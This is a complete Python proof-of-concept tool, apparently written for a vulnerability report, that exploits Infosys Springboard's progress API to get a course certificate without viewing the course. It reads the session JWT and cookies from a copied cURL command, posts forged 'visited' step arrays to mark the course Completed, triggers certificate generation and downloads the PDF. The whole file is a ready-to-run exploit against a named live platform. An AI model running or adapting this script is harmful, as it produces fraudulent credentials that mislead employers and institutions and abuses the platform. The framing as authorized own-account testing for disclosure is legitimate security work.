#!/usr/bin/env python3
r"""
FINDING-01 PoC - Infosys Springboard (Wingspan)
External vendor content completion bypass -> certificate without viewing course.

Professional interactive CLI tool. Session values are auto-extracted from a
copied browser cURL command stored in a .txt file (default: curl.txt):

    - Base URL / origin
    - Bearer JWT (authorization header)
    - Cookie header (-H 'cookie:' or -b)
    - wid / org / rootorg / langcode / locale / user-agent / referer / hostpath
    - content id and wid from query params or POST body (when present)

Any missing value is asked interactively. Nothing is hardcoded.

Dev     : Shashank
Version : 1.1
Usage   : python poc_certificate_bypass.py
          python poc_certificate_bypass.py --curl-file path\to\curl.txt

Requires:
    pip install requests
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import re
import shlex
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlsplit

try:
    import requests
except ImportError:
    sys.exit("requests is missing. Install it with:  pip install requests")

# Make Unicode output safe on Windows terminals / redirected streams.
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

# ---------------------------------------------------------------------------
# Branding
# ---------------------------------------------------------------------------
TOOL_NAME = "SPRINGBOARD CERT BYPASS"
TOOL_VERSION = "1.1"
TOOL_DEV = "Shashank"

# ---------------------------------------------------------------------------
# Defaults (override at the prompts)
# ---------------------------------------------------------------------------
DEFAULT_BASE = "https://infyspringboard.onwingspan.com"
DEFAULT_ROOT_ORG = "infosysheadstart"
DEFAULT_CONTENT_ID = "lex_auth_0140053589327298567054"  # C Programming (Skillsoft/Percipio)
DEFAULT_MAX_SIZE = 10
DEFAULT_LANGCODE = "en"
DEFAULT_LOCALE = "en"
DEFAULT_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36"
)


# ---------------------------------------------------------------------------
# ANSI color engine
# ---------------------------------------------------------------------------
class Palette:
    RESET = "\033[0m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"
    GRAY = "\033[90m"


COLOR_ENABLED = True


def enable_windows_ansi() -> None:
    """Turn on Virtual Terminal Processing so ANSI colors work on Windows."""
    if os.name != "nt":
        return
    try:
        import ctypes

        kernel32 = ctypes.windll.kernel32
        ENABLE_VIRTUAL_TERMINAL_PROCESSING = 0x0004
        for std_handle in (-11, -12):  # STD_OUTPUT_HANDLE, STD_ERROR_HANDLE
            handle = kernel32.GetStdHandle(std_handle)
            mode = ctypes.c_uint()
            if kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
                kernel32.SetConsoleMode(handle, mode.value | ENABLE_VIRTUAL_TERMINAL_PROCESSING)
    except Exception:
        pass


def init_colors(disabled: bool = False) -> None:
    global COLOR_ENABLED
    tty = bool(getattr(sys.stdout, "isatty", lambda: False)())
    COLOR_ENABLED = not disabled and not os.environ.get("NO_COLOR") and tty
    if COLOR_ENABLED:
        enable_windows_ansi()


def colorize(text: str, *styles: str) -> str:
    if not COLOR_ENABLED:
        return text
    return "".join(styles) + text + Palette.RESET


def paint_http(code: int) -> str:
    if 200 <= code < 300:
        col = Palette.GREEN
    elif 300 <= code < 400:
        col = Palette.CYAN
    elif code in (401, 403):
        col = Palette.RED
    elif 400 <= code < 500:
        col = Palette.YELLOW
    elif code >= 500:
        col = Palette.RED
    else:
        col = Palette.GRAY
    return colorize(f"HTTP {code}", Palette.BOLD, col)


# ---------------------------------------------------------------------------
# JSON syntax highlighting
# ---------------------------------------------------------------------------
_JSON_TOKEN = re.compile(
    r'"(?:\\.|[^"\\])*"|\b(?:true|false|null)\b|-?\d+(?:\.\d+)?(?:[eE][+-]?\d+)?'
)


def render_json(obj: Any, limit: int = 1200) -> str:
    try:
        text = json.dumps(obj, ensure_ascii=False, indent=2)
    except Exception:
        text = str(obj)
    if len(text) > limit:
        text = text[:limit] + "\n... [truncated]"
    if not COLOR_ENABLED:
        return text

    out: list[str] = []
    pos = 0
    for match in _JSON_TOKEN.finditer(text):
        out.append(text[pos:match.start()])
        token = match.group(0)
        if token.startswith('"'):
            rest = text[match.end():]
            if re.match(r"\s*:", rest):
                out.append(colorize(token, Palette.CYAN, Palette.BOLD))  # key
            else:
                out.append(colorize(token, Palette.GREEN))               # string value
        elif token in ("true", "false", "null"):
            out.append(colorize(token, Palette.MAGENTA))
        else:
            out.append(colorize(token, Palette.YELLOW))
        pos = match.end()
    out.append(text[pos:])
    return "".join(out)


def print_json_block(obj: Any, limit: int = 1200) -> None:
    for line in render_json(obj, limit).splitlines():
        print("      " + line)


# ---------------------------------------------------------------------------
# Console UI helpers
# ---------------------------------------------------------------------------
def tag(label: str, color: str) -> str:
    return colorize(f"[{label}]", Palette.BOLD, color)


def log_info(message: str) -> None:
    print(f"  {tag('INFO', Palette.CYAN)} {message}")


def log_ok(message: str) -> None:
    print(f"  {tag(' OK ', Palette.GREEN)} {colorize(message, Palette.GREEN)}")


def log_warn(message: str) -> None:
    print(f"  {tag('WARN', Palette.YELLOW)} {colorize(message, Palette.YELLOW)}")


def log_fail(message: str) -> None:
    print(f"  {tag('FAIL', Palette.RED)} {colorize(message, Palette.RED)}")


def log_step(index: int, total: int, title: str) -> None:
    line = f" STEP {index}/{total}  {title} "
    side = max(0, 72 - len(line))
    print()
    print(colorize("━" * 2 + line + "━" * side, Palette.BOLD, Palette.CYAN))


def print_banner() -> None:
    width = 74

    def row(text: str, style: str = Palette.WHITE) -> str:
        cell = f"  {text}"[:width].ljust(width)
        return (
            colorize("║", Palette.CYAN)
            + colorize(cell, style)
            + colorize("║", Palette.CYAN)
        )

    print(colorize("╔" + "═" * width + "╗", Palette.CYAN))
    print(row(f"{TOOL_NAME}  ·  v{TOOL_VERSION}", Palette.BOLD + Palette.WHITE))
    print(row("FINDING-01 — External vendor content completion bypass", Palette.GRAY))
    print(row("", Palette.WHITE))
    print(row(f"Dev      : {TOOL_DEV}", Palette.BOLD + Palette.MAGENTA))
    print(row("Target   : infyspringboard.onwingspan.com", Palette.CYAN))
    print(row("Usage    : Authorized own-account testing only", Palette.GREEN))
    print(colorize("╚" + "═" * width + "╝", Palette.CYAN))


def style_prompt(label: str, hint_text: str = "", required: bool = False) -> str:
    bullet = colorize("▸", Palette.BOLD, Palette.CYAN)
    req = colorize(" *", Palette.BOLD, Palette.RED) if required else ""
    hint = f" {colorize(f'[{hint_text}]', Palette.GRAY)}" if hint_text else ""
    return f"  {bullet} {colorize(label, Palette.BOLD, Palette.WHITE)}{req}{hint}: "


def ask(
    label: str,
    default: str = "",
    required: bool = False,
    display_default: str | None = None,
) -> str:
    """Prompt the user for a value. Blank input accepts the default."""
    if default:
        hint_text = display_default if display_default is not None else f"default: {default}"
    else:
        hint_text = display_default or ""
    while True:
        value = input(style_prompt(label, hint_text, required)).strip()
        if not value and default:
            return default
        if value or not required:
            return value
        log_warn("This value is required.")


def print_result_box(content_id: str, cert_url: str, pdf_path: Path | None) -> None:
    print()
    print(colorize("┌─ RESULT " + "─" * 64, Palette.BOLD, Palette.GREEN))
    print(f"  {colorize('Content ID', Palette.GRAY)}      : {colorize(content_id, Palette.CYAN)}")
    print(f"  {colorize('Certificate URL', Palette.GRAY)} : {colorize(cert_url, Palette.BOLD, Palette.GREEN)}")
    if pdf_path:
        print(f"  {colorize('PDF saved', Palette.GRAY)}       : {colorize(str(pdf_path), Palette.GREEN)}")
    print(colorize("└" + "─" * 72, Palette.BOLD, Palette.GREEN))


# ---------------------------------------------------------------------------
# Session / input helpers
# ---------------------------------------------------------------------------
def clean_token(raw: str) -> str:
    """Accept a raw JWT, 'Bearer <jwt>', or an 'authorization: Bearer <jwt>' line."""
    token = raw.strip()
    token = re.sub(r"(?i)^authorization\s*:\s*", "", token).strip()
    token = re.sub(r"(?i)^bearer\s+", "", token).strip()
    token = token.strip("'\"")
    token = "".join(token.split())
    return token


def clean_cookie(raw: str) -> str:
    """Accept a Cookie header value, with or without a leading 'Cookie:'."""
    cookie = raw.strip().strip("'\"")
    cookie = re.sub(r"(?i)^cookie\s*:\s*", "", cookie).strip()
    return cookie


def decode_jwt_payload(token: str) -> dict[str, Any] | None:
    """Best-effort payload decode for display only (does NOT verify signature)."""
    try:
        part = token.split(".")[1]
        part += "=" * (-len(part) % 4)
        return json.loads(base64.urlsafe_b64decode(part).decode("utf-8"))
    except Exception:
        return None


# ---------------------------------------------------------------------------
# cURL command parser (auto-extract session values from a txt file)
# ---------------------------------------------------------------------------
@dataclass
class CurlData:
    url: str = ""
    base: str = ""
    token: str = ""
    cookie: str = ""
    wid: str = ""
    content_id: str = ""
    org: str = ""
    rootorg: str = ""
    langcode: str = ""
    locale: str = ""
    user_agent: str = ""
    referer: str = ""
    origin: str = ""
    hostpath: str = ""

    def found_any(self) -> bool:
        return bool(self.token or self.cookie or self.wid or self.url)


def _fallback_tokens(text: str) -> list[str]:
    """Loose tokenizer for cURL commands with unusual quoting."""
    out: list[str] = []
    for m in re.finditer(r'"(?:\\.|[^"\\])*"|\'(?:\\.|[^\'\\])*\'|\S+', text):
        tok = m.group(0)
        if len(tok) >= 2 and tok[0] == tok[-1] and tok[0] in ("'", '"'):
            tok = tok[1:-1]
        tok = tok.replace('\\"', '"').replace("\\'", "'")
        out.append(tok)
    return out


_HEADER_RE = re.compile(
    r'(?:(?:-H|--header)\s+)(?:"((?:\\.|[^"\\])*)"|\'((?:\\.|[^\'\\])*)\'|([^\s]+))'
)
_COOKIE_RE = re.compile(
    r'(?:(?:-b|--cookie)\s+)(?:"((?:\\.|[^"\\])*)"|\'((?:\\.|[^\'\\])*)\'|([^\s]+))'
)


def _regex_headers(text: str) -> dict[str, str]:
    """Fallback header extraction for cmd/PowerShell style quoting."""
    headers: dict[str, str] = {}
    for m in _HEADER_RE.finditer(text):
        raw = next((g for g in m.groups() if g is not None), "")
        raw = raw.replace('\\"', '"').strip()
        if ":" in raw:
            name, value = raw.split(":", 1)
            headers.setdefault(name.strip().lower(), value.strip())
    return headers


def _regex_cookie(text: str) -> str:
    for m in _COOKIE_RE.finditer(text):
        raw = next((g for g in m.groups() if g is not None), "")
        if raw:
            return raw.replace('\\"', '"').strip()
    return ""


def _regex_json_value(raw: str, keys: tuple[str, ...]) -> str:
    """Fallback: pull a value for key(s) from cmd-escaped JSON/form body."""
    cleaned = raw.replace('^\\"', '"').replace('^"', '"').replace("^'", "'").replace("^", "")
    for key in keys:
        m = re.search(
            rf'(?i)["\']?{re.escape(key)}["\']?\s*[:=]\s*["\']?([A-Za-z0-9._\-]+)',
            cleaned,
        )
        if m:
            return m.group(1)
    return ""


def parse_curl_command(text: str) -> CurlData:
    """Parse a copied cURL command (bash/zsh/cmd/PowerShell style)."""
    data = CurlData()
    raw = text.lstrip("\ufeff").strip()
    if not raw:
        return data

    # Normalize Windows cmd escaping and line continuations.
    raw = re.sub(r"\^\r?\n", " ", raw)
    raw = re.sub(r"\\\r?\n", " ", raw)
    raw = raw.replace('^"', '"').replace("^&", "&").replace("^'", "'")
    if raw.startswith("$ "):
        raw = raw[2:].strip()

    try:
        lexer = shlex.shlex(raw, posix=True)
        lexer.whitespace_split = True
        lexer.commenters = ""
        tokens = list(lexer)
    except ValueError:
        tokens = _fallback_tokens(raw)

    # Strip a leading 'curl' / 'curl.exe' if present.
    if tokens and tokens[0].lower() in ("curl", "curl.exe"):
        tokens = tokens[1:]

    headers: dict[str, str] = {}
    data_parts: list[str] = []
    url = ""
    cookie_flag = ""

    value_opts = {
        "-H": "header", "--header": "header",
        "-b": "cookie", "--cookie": "cookie",
        "-X": "method", "--request": "method",
        "-d": "data", "--data": "data", "--data-raw": "data",
        "--data-binary": "data", "--data-ascii": "data", "--data-urlencode": "data",
        "-A": "useragent", "--user-agent": "useragent",
        "-e": "referer", "--referer": "referer",
        "--url": "url",
    }

    i = 0
    while i < len(tokens):
        tok = tokens[i]
        opt, eq, inline_val = tok.partition("=")
        opt_l = opt.lower()

        if opt_l in value_opts and (eq or opt_l == tok.lower()):
            if eq:
                val = inline_val
                i += 1
            elif i + 1 < len(tokens):
                val = tokens[i + 1]
                i += 2
            else:
                break
            kind = value_opts[opt_l]
            if kind == "header":
                if ":" in val:
                    name, hval = val.split(":", 1)
                    headers[name.strip().lower()] = hval.strip()
            elif kind == "cookie":
                cookie_flag = val.strip()
            elif kind == "data":
                data_parts.append(val)
            elif kind == "url":
                url = url or val.strip()
            elif kind == "useragent":
                headers.setdefault("user-agent", val.strip())
            elif kind == "referer":
                headers.setdefault("referer", val.strip())
            continue

        if tok.startswith("-"):
            i += 1
            continue

        if not url:
            url = tok.strip()
        i += 1

    # Fallback regex extraction for headers/cookie if tokenization missed any.
    rx_headers = _regex_headers(raw)
    for name, value in rx_headers.items():
        headers.setdefault(name, value)
    if not cookie_flag:
        cookie_flag = _regex_cookie(raw)

    data.url = url
    if url.startswith(("http://", "https://")):
        parts = urlsplit(url)
        data.base = f"{parts.scheme}://{parts.netloc}"
        q = {k.lower(): v[0] for k, v in parse_qs(parts.query).items() if v}
        data.content_id = q.get("content_id") or q.get("contentid") or q.get("identifier") or ""
        data.wid = q.get("user_id") or q.get("userid") or q.get("wid") or ""
        data.org = q.get("org") or ""
        data.rootorg = q.get("rootorg") or q.get("root_org") or ""
        data.langcode = q.get("langcode") or ""
        data.locale = q.get("locale") or ""

    data.token = clean_token(headers.get("authorization", ""))
    data.cookie = clean_cookie(cookie_flag or headers.get("cookie", ""))
    data.wid = headers.get("wid") or headers.get("x-wid") or data.wid
    data.org = headers.get("org") or data.org
    data.rootorg = headers.get("rootorg") or headers.get("root-org") or headers.get("root_org") or data.rootorg
    data.langcode = headers.get("langcode") or data.langcode
    data.locale = headers.get("locale") or data.locale
    data.user_agent = headers.get("user-agent", "")
    data.referer = headers.get("referer", "")
    data.origin = headers.get("origin", "")
    data.hostpath = headers.get("hostpath", "")

    # Body may contain userId / contentId / identifier (JSON or form-encoded).
    body_objs: list[dict[str, Any]] = []
    for part in data_parts:
        candidate = part.strip()
        try:
            obj = json.loads(candidate)
            if isinstance(obj, dict):
                body_objs.append(obj)
        except Exception:
            if "=" in candidate:
                form = {k.lower(): v[0] for k, v in parse_qs(candidate).items() if v}
                if form:
                    body_objs.append(form)
    for obj in body_objs:
        low = {str(k).lower(): v for k, v in obj.items()}
        if not data.content_id:
            data.content_id = str(low.get("contentid") or low.get("content_id") or low.get("identifier") or "")
        if not data.wid:
            data.wid = str(low.get("userid") or low.get("user_id") or low.get("wid") or "")

    # Last-resort fallback for cmd-escaped bodies that shlex could not decode.
    if not data.content_id:
        data.content_id = _regex_json_value(raw, ("contentId", "content_id", "identifier", "courseId"))
    if not data.wid:
        data.wid = _regex_json_value(raw, ("userId", "user_id", "wid"))

    # JWT claims can fill wid (and org-ish info) when absent from headers/query.
    payload = decode_jwt_payload(data.token)
    if payload:
        if not data.wid:
            data.wid = str(payload.get("wid") or payload.get("user_id") or "")
        if not data.org:
            data.org = str(payload.get("org") or "")
        if not data.rootorg:
            data.rootorg = str(payload.get("rootOrg") or payload.get("rootorg") or "")

    return data


def mask_token(token: str) -> str:
    if not token:
        return "not found"
    if len(token) <= 24:
        return "***"
    return f"{token[:10]}...{token[-6:]}"


def cookie_names(cookie: str) -> str:
    names = []
    for part in cookie.split(";"):
        part = part.strip()
        if part:
            names.append(part.split("=", 1)[0].strip())
    return ", ".join(names) if names else "none"


def summarize_curl(parsed: CurlData, source: str) -> None:
    log_info(f"curl source : {source}")
    if parsed.url:
        shown = parsed.url if len(parsed.url) <= 100 else parsed.url[:100] + "..."
        log_info(f"URL         : {shown}")
    log_info(f"Base origin : {parsed.base or 'not found'}")
    log_info(f"Bearer JWT  : {mask_token(parsed.token)}" + ("  (auto)" if parsed.token else ""))
    log_info(f"Cookies     : {cookie_names(parsed.cookie)}" + ("  (auto)" if parsed.cookie else ""))
    log_info(f"wid         : {parsed.wid or 'not found'}")
    log_info(f"content id  : {parsed.content_id or 'not found'}")
    log_info(f"org/rootorg : {parsed.org or '-'} / {parsed.rootorg or '-'}")
    log_info(f"lang/locale : {parsed.langcode or '-'} / {parsed.locale or '-'}")
    log_info(f"User-Agent  : {'captured' if parsed.user_agent else 'not found'}")


def load_curl_input(args: argparse.Namespace) -> tuple[str, str]:
    """Return (curl_command_text, source_description)."""
    if args.curl_file:
        candidate = args.curl_file.strip().strip("'\"")
        p = Path(candidate).expanduser()
        if not p.exists():
            log_fail(f"curl file not found: {p}")
            return "", ""
        try:
            return p.read_text(encoding="utf-8-sig", errors="replace"), str(p)
        except Exception as exc:
            log_fail(f"Could not read {p}: {exc}")
            return "", ""

    default_path = ""
    for cand in (Path("curl.txt"), Path(__file__).resolve().parent / "curl.txt"):
        if cand.exists():
            default_path = str(cand)
            break

    raw = ask(
        "curl.txt path (or paste curl command; Enter to skip)",
        default_path,
        display_default="curl.txt" if default_path else None,
    )
    if not raw:
        return "", ""

    raw = raw.strip().strip("'\"")
    if re.match(r"(?i)^curl(\.exe)?\s", raw):
        return raw, "inline curl command"

    p = Path(raw).expanduser()
    if not p.exists():
        log_warn(f"File not found: {p} — continuing with manual input.")
        return "", ""
    try:
        return p.read_text(encoding="utf-8-sig", errors="replace"), str(p)
    except Exception as exc:
        log_warn(f"Could not read {p}: {exc} — continuing with manual input.")
        return "", ""


# ---------------------------------------------------------------------------
# HTTP helpers
# ---------------------------------------------------------------------------
def build_headers(
    token: str,
    wid: str,
    root_org: str,
    base: str,
    cookie: str,
    langcode: str,
    locale: str,
    caller: bool = False,
    user_agent: str = "",
    referer: str = "",
    origin: str = "",
    hostpath: str = "",
) -> dict[str, str]:
    host = hostpath or base.replace("https://", "").replace("http://", "").strip("/")
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Origin": origin or base,
        "Referer": referer or f"{base}/web/en/page/home",
        "wid": wid,
        "org": root_org,
        "rootorg": root_org,
        "langcode": langcode,
        "locale": locale,
        "hostpath": host,
        "User-Agent": user_agent or DEFAULT_UA,
    }
    if caller:
        headers["x-wingspan-caller"] = "wingspan"
    if cookie:
        headers["Cookie"] = cookie
    return headers


def request_json(
    session: requests.Session,
    method: str,
    url: str,
    headers: dict[str, str],
    body: dict[str, Any] | None = None,
    params: dict[str, str] | None = None,
    timeout: int = 40,
) -> tuple[int, Any]:
    """Send a request and return (status_code, parsed_json_or_text)."""
    try:
        resp = session.request(
            method, url, headers=headers, json=body, params=params, timeout=timeout
        )
    except requests.RequestException as exc:
        return 0, f"request error: {exc}"
    try:
        data = resp.json() if resp.content else None
    except ValueError:
        data = resp.text
    return resp.status_code, data


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="poc_certificate_bypass.py",
        description=(
            "FINDING-01 PoC — Infosys Springboard external vendor content "
            "completion bypass -> certificate without viewing the course."
        ),
        epilog=f"Dev: {TOOL_DEV}  |  Authorized own-account testing only.",
    )
    parser.add_argument(
        "--curl-file",
        metavar="PATH",
        help="Path to .txt file containing a copied browser cURL command "
             "(default: ./curl.txt if present, otherwise asked interactively)",
    )
    parser.add_argument(
        "--no-color",
        action="store_true",
        help="Disable ANSI colors (also honored via NO_COLOR env var)",
    )
    parser.add_argument(
        "--version",
        action="version",
        version=f"%(prog)s {TOOL_VERSION}  (Dev: {TOOL_DEV})",
    )
    return parser.parse_args(argv)


# ---------------------------------------------------------------------------
# Main flow
# ---------------------------------------------------------------------------
def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    init_colors(disabled=args.no_color)
    print_banner()

    # ------------------------------------------------------------------
    # 0. Load session values from curl.txt
    # ------------------------------------------------------------------
    log_step(0, 5, "Session input (auto from curl command)")
    raw_curl, source = load_curl_input(args)
    parsed = parse_curl_command(raw_curl) if raw_curl else CurlData()
    if parsed.found_any():
        summarize_curl(parsed, source)
        if parsed.base and "onwingspan.com" not in parsed.base.lower():
            log_warn("URL origin is not *.onwingspan.com — verify this is the intended target.")
    elif raw_curl:
        log_warn("Could not extract any session values from the curl input.")
    else:
        log_warn("No curl input provided — all values will be asked manually.")

    base = ask("Base URL", parsed.base or DEFAULT_BASE).rstrip("/")
    root_org = ask("root org", parsed.rootorg or parsed.org or DEFAULT_ROOT_ORG)
    wid = ask("Your wid (user id)", parsed.wid, required=True)
    content_id = ask("Content id (learning path)", parsed.content_id or DEFAULT_CONTENT_ID)
    max_size = ask("maxSize / visited steps", str(DEFAULT_MAX_SIZE))

    token_raw = ask(
        "Bearer JWT (paste token; Enter = use from curl)",
        parsed.token,
        required=True,
        display_default="from curl" if parsed.token else "",
    )
    token = clean_token(token_raw)
    if not token or token.count(".") != 2:
        log_fail("That does not look like a JWT (expected 3 dot-separated parts).")
        return 1

    cookie_raw = ask(
        "Cookie header (Enter = use from curl / paste cookies / type 'none')",
        parsed.cookie,
        display_default=f"{len(parsed.cookie.split(';'))} from curl" if parsed.cookie else "",
    )
    cookie = "" if cookie_raw.strip().lower() == "none" else clean_cookie(cookie_raw)

    langcode = ask("langcode", parsed.langcode or DEFAULT_LANGCODE)
    locale = ask("locale", parsed.locale or DEFAULT_LOCALE)

    payload = decode_jwt_payload(token)
    print()
    if payload:
        exp = payload.get("exp")
        email = payload.get("email", "?")
        sub = payload.get("sub", "?")
        iss = payload.get("iss", "?")
        log_info(f"Account : {colorize(str(email), Palette.BOLD, Palette.WHITE)}")
        log_info(f"Sub     : {sub}")
        log_info(f"Issuer  : {iss}")
        if isinstance(exp, (int, float)):
            exp_str = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime(exp))
            remaining_h = (exp - time.time()) / 3600
            log_info(f"Token exp: {exp_str}  ({remaining_h:.1f}h remaining)")
            if time.time() >= exp:
                log_fail("This JWT looks expired. Get a fresh one from DevTools.")
                return 1
    log_info(f"Cookie  : {'provided' if cookie else 'none (optional)'}")

    try:
        max_size_int = int(max_size)
        if max_size_int < 1:
            raise ValueError
    except ValueError:
        log_fail("maxSize must be a positive integer.")
        return 2

    api = f"{base}/api-gw/wn-apis/{root_org}"
    session = requests.Session()
    started_at = time.monotonic()

    effective_ua = parsed.user_agent or DEFAULT_UA

    def headers(caller: bool = False) -> dict[str, str]:
        return build_headers(
            token, wid, root_org, base, cookie, langcode, locale, caller=caller,
            user_agent=effective_ua,
            referer=parsed.referer,
            origin=parsed.origin,
            hostpath=parsed.hostpath,
        )

    elig_url = f"{api}/certificate-consumer/v1/certificate/eligibility"
    calc_url = f"{api}/progress/v1/progress/calculate"

    def cert_eligibility() -> tuple[int, Any]:
        return request_json(
            session,
            "GET",
            elig_url,
            headers(),
            params={"user_id_type": "wid", "user_id": wid, "content_id": content_id},
        )

    def progress_eligibility() -> tuple[int, Any]:
        return request_json(
            session,
            "POST",
            f"{api}/progress/v1/progress/eligibility",
            headers(caller=True),
            {"content_id": content_id, "user_id": wid},
        )

    # ------------------------------------------------------------------
    # 1. Baseline - certificate eligibility (should be not eligible)
    # ------------------------------------------------------------------
    log_step(1, 5, "Baseline certificate eligibility (read-only)")
    code, data = cert_eligibility()
    print(f"      {paint_http(code)}")
    print_json_block(data)
    if code == 401:
        log_fail("401 — token/cookies invalid or not for this origin. Re-copy the Bearer token and cookies.")
        return 1

    # ------------------------------------------------------------------
    # 2. Forge completion via progress/calculate visited array
    # ------------------------------------------------------------------
    log_step(2, 5, "Forge progress completion (visited array)")
    code, data = progress_eligibility()
    print(f"      progress/eligibility before -> {paint_http(code)}")
    print_json_block(data)

    for label, visited in (
        ("warm-up visited:[1]", [1]),
        (f"full visited:[1..{max_size_int}]", list(range(1, max_size_int + 1))),
    ):
        body = {
            "maxSize": max_size_int,
            "visited": visited,
            "contentId": content_id,
            "userId": wid,
        }
        code, data = request_json(session, "POST", calc_url, headers(caller=True), body)
        print()
        print(f"      calculate [{label}] -> {paint_http(code)}")
        print_json_block(data)
        if code == 401:
            log_fail("401 — token/cookies invalid. Re-copy them and retry.")
            return 1
        if code == 200 and isinstance(data, dict):
            row = (data.get("contents") or {}).get(content_id, {})
            if row:
                print(
                    f"      {colorize('state', Palette.GRAY)} -> "
                    f"progress={colorize(str(row.get('progress')), Palette.BOLD, Palette.YELLOW)} "
                    f"| firstCompletedBy={colorize(str(row.get('firstCompletedBy')), Palette.CYAN)} "
                    f"| firstCompletedOn={colorize(str(row.get('firstCompletedOn')), Palette.CYAN)}"
                )
        time.sleep(0.5)

    code, data = progress_eligibility()
    print()
    print(f"      progress/eligibility after -> {paint_http(code)}")
    print_json_block(data)
    row = ((data or {}).get("result") or {}).get(content_id, {}) if isinstance(data, dict) else {}
    if row.get("status") != "Completed":
        log_fail(f"Expected status 'Completed' but got {row.get('status')!r}. Stopping before generate.")
        return 3
    log_ok("Progress is now Completed (no course viewing happened).")

    # ------------------------------------------------------------------
    # 3. Certificate eligibility + generate
    # ------------------------------------------------------------------
    log_step(3, 5, "Certificate eligibility after completion")
    code, data = cert_eligibility()
    print(f"      {paint_http(code)}")
    print_json_block(data)

    existing_url = None
    if isinstance(data, dict):
        existing_url = (data.get(content_id) or {}).get("certificateURL")

    cert_url = existing_url
    if not cert_url:
        log_step(4, 5, "Generate certificate (POST)")
        gen_url = f"{api}/certificate-consumer/v1/certificate/generate"
        gen_body = {
            "identifier": content_id,
            "userId": wid,
            "contentId": content_id,
            "userIdType": "wid",
        }
        code, data = request_json(session, "POST", gen_url, headers(), gen_body, timeout=60)
        print(f"      generate -> {paint_http(code)}")
        print_json_block(data)
        if code == 401:
            log_fail("401 — token/cookies invalid.")
            return 1
        if code not in (200, 201, 202, 204):
            log_fail(f"generate did not return success (HTTP {code}).")
            return 4
        log_ok(f"Generate accepted ({paint_http(code)}).")

        log_step(5, 5, "Poll certificate eligibility for certificateURL")
        for attempt in range(1, 13):
            time.sleep(5)
            code, data = cert_eligibility()
            row = (data.get(content_id) or {}) if isinstance(data, dict) else {}
            cert_url = row.get("certificateURL")
            print(
                f"      poll {attempt:>2}: {paint_http(code)} "
                f"userEligible={colorize(str(row.get('userEligible')), Palette.YELLOW)} "
                f"certificateURL={colorize(str(cert_url), Palette.GREEN if cert_url else Palette.GRAY)}"
            )
            if cert_url:
                break
    else:
        log_ok("Certificate URL already present — skipping generate.")

    if not cert_url:
        log_fail("No certificateURL yet. Re-run the script or poll eligibility again shortly.")
        return 5

    log_ok("Certificate issued.")

    # ------------------------------------------------------------------
    # 4. Download PDF
    # ------------------------------------------------------------------
    print()
    print(colorize("━" * 2 + " DOWNLOAD  certificate PDF " + "━" * 44, Palette.BOLD, Palette.CYAN))
    out_dir = Path("certificate_output")
    out_dir.mkdir(exist_ok=True)
    pdf_path: Path | None = out_dir / f"certificate_{content_id}.pdf"
    try:
        with session.get(cert_url, stream=True, timeout=60, headers={"User-Agent": effective_ua}) as r:
            print(
                f"      download -> {paint_http(r.status_code)}  "
                f"content-type={colorize(str(r.headers.get('content-type')), Palette.CYAN)}  "
                f"size={colorize(str(r.headers.get('content-length')), Palette.YELLOW)}"
            )
            if r.status_code == 200:
                with open(pdf_path, "wb") as f:
                    for chunk in r.iter_content(chunk_size=65536):
                        if chunk:
                            f.write(chunk)
                log_ok(f"Saved: {pdf_path.resolve()} ({pdf_path.stat().st_size} bytes)")
                if pdf_path.read_bytes()[:5] != b"%PDF-":
                    log_warn("Saved file does not start with %PDF-")
            else:
                pdf_path = None
                log_warn(f"Could not download PDF (HTTP {r.status_code}).")
    except Exception as exc:
        pdf_path = None
        log_warn(f"Could not download PDF: {exc}")

    elapsed = time.monotonic() - started_at
    print_result_box(content_id, cert_url, pdf_path)
    print()
    print(colorize("═" * 74, Palette.BOLD, Palette.GREEN))
    print(
        colorize(
            f"  DONE — FINDING-01 reproduced on your own account   ({elapsed:.1f}s)",
            Palette.BOLD,
            Palette.GREEN,
        )
    )
    print(colorize("═" * 74, Palette.BOLD, Palette.GREEN))
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print(colorize("\n  Aborted by user.", Palette.YELLOW))
        sys.exit(130)
